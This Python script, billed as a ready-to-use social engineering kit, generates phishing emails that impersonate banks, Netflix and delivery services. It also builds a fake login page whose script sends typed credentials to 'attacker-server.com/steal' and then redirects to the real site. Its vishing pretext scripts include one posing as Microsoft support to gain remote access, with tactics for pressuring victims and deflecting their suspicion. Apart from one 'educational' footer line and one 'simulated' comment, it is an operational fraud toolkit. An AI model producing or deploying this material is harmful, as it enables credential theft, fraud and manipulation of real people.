#!/usr/bin/env python3
"""
Social Engineering Kit - Ready-to-use manipulation scripts
Because humans are the weakest link
"""

import random
import time

class SocialEngineeringKit:
    def __init__(self):
        self.phishing_templates = {
            "password_reset": {
                "subject": "URGENT: Password Reset Required",
                "body": """Dear User,

Our security system has detected suspicious activity on your account.
To prevent unauthorized access, you must reset your password immediately.

Click here to reset: http://fake-security-portal.com/reset

If you did not request this change, please contact support immediately.

Sincerely,
Security Team""",
                "urgency": "high"
            },
            
            "bank_alert": {
                "subject": "Important: Unusual Transaction Detected",
                "body": """Account Holder,

We detected an unusual transaction of $1,234.56 from your account.
If this was not you, please verify your account immediately.

Verify here: http://secure-bank-verify.com/login

Failure to verify within 24 hours will result in account suspension.

Regards,
Fraud Prevention Department""",
                "urgency": "critical"
            },
            
            "package_delivery": {
                "subject": "Package Delivery Failed - Action Required",
                "body": """Hello,

Your package could not be delivered due to incorrect address information.
Please update your delivery details immediately.

Update address: http://delivery-update-portal.com/track

Your package will be returned to sender in 48 hours.

Thank you,
Delivery Service""",
                "urgency": "medium"
            },
            
            "netflix_account": {
                "subject": "Netflix: Payment Issue Detected",
                "body": """Dear Netflix Member,

We were unable to process your most recent payment.
Your account will be suspended unless you update your payment method.

Update payment: http://netflix-billing-update.com/secure

If your account is suspended, you will lose all saved preferences.

The Netflix Team""",
                "urgency": "high"
            }
        }
    
    def generate_phishing_email(self, template_type=None):
        if template_type is None:
            template_type = random.choice(list(self.phishing_templates.keys()))
        
        template = self.phishing_templates[template_type]
        
        email = f"""
Subject: {template['subject']}

{template['body']}

---
This is a simulated phishing email for educational purposes.
"""
        
        return email
    
    def generate_fake_login_page(self, service="facebook"):
        html_template = f"""<!DOCTYPE html>
<html>
<head>
    <title>{service.capitalize()} - Please Log In</title>
    <style>
        body {{ font-family: Arial, sans-serif; background: #f0f2f5; }}
        .login-box {{ width: 300px; margin: 100px auto; background: white; padding: 30px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        input {{ width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; }}
        button {{ width: 100%; padding: 10px; background: #1877f2; color: white; border: none; border-radius: 4px; cursor: pointer; }}
        .logo {{ text-align: center; margin-bottom: 20px; }}
    </style>
</head>
<body>
    <div class="login-box">
        <div class="logo">
            <h2>{service.capitalize()}</h2>
        </div>
        <form action="/login" method="post">
            <input type="text" name="username" placeholder="Email or Phone Number" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Log In</button>
        </form>
        <p style="text-align: center; margin-top: 20px; font-size: 12px; color: #666;">
            <a href="#">Forgot password?</a>
        </p>
    </div>
    <script>
        document.querySelector('form').addEventListener('submit', function(e) {{
            e.preventDefault();
            var username = document.querySelector('[name="username"]').value;
            var password = document.querySelector('[name="password"]').value;
            
            // Send credentials to attacker (simulated)
            fetch('https://attacker-server.com/steal', {{
                method: 'POST',
                body: JSON.stringify({{username: username, password: password}}),
                headers: {{'Content-Type': 'application/json'}}
            }});
            
            alert('Login successful! Redirecting...');
            window.location.href = 'https://www.{service}.com';
        }});
    </script>
</body>
</html>"""
        
        return html_template
    
    def generate_pretext(self, scenario="tech_support"):
        pretexts = {
            "tech_support": {
                "opening": "Hello, this is John from Microsoft Windows Support.",
                "problem": "We're detecting virus activity from your IP address.",
                "solution": "I need remote access to your computer to remove the threat.",
                "urgency": "This must be done within the next hour."
            },
            
            "bank_security": {
                "opening": "Good morning, this is Sarah from Fraud Prevention.",
                "problem": "We've detected suspicious transactions on your account.",
                "solution": "I need you to verify your identity and recent transactions.",
                "urgency": "Your account will be frozen in 30 minutes if not verified."
            },
            
            "survey_prize": {
                "opening": "Congratulations! You've been selected for our customer survey.",
                "problem": "To claim your $500 gift card, we need to verify some information.",
                "solution": "Just answer a few questions about your online habits.",
                "urgency": "This offer expires in 24 hours."
            }
        }
        
        if scenario not in pretexts:
            scenario = random.choice(list(pretexts.keys()))
        
        pretext = pretexts[scenario]
        
        script = f"""
PRE-TEXT SCRIPT: {scenario.replace('_', ' ').title()}
==============================================

1. INTRODUCTION:
"{pretext['opening']}"

2. CREATE URGENCY:
"{pretext['problem']}"

3. OFFER SOLUTION:
"{pretext['solution']}"

4. APPLY PRESSURE:
"{pretext['urgency']}"

5. HANDLE OBJECTIONS:
- If they ask for callback number: "Our system shows we called from the main line"
- If they want to call back: "The case will be closed if you hang up"
- If they're suspicious: "This is standard procedure for all our customers"

6. GET COMPLIANCE:
- Guide them step by step
- Use technical jargon to confuse
- Confirm each piece of information enthusiastically
"""
        
        return script

if __name__ == "__main__":
    kit = SocialEngineeringKit()
    
    print("=== PHISHING EMAIL ===")
    print(kit.generate_phishing_email())
    
    print("\n=== FAKE LOGIN PAGE ===")
    print(kit.generate_fake_login_page("facebook"))
    
    print("\n=== PRETEXT SCRIPT ===")
    print(kit.generate_pretext("tech_support"))
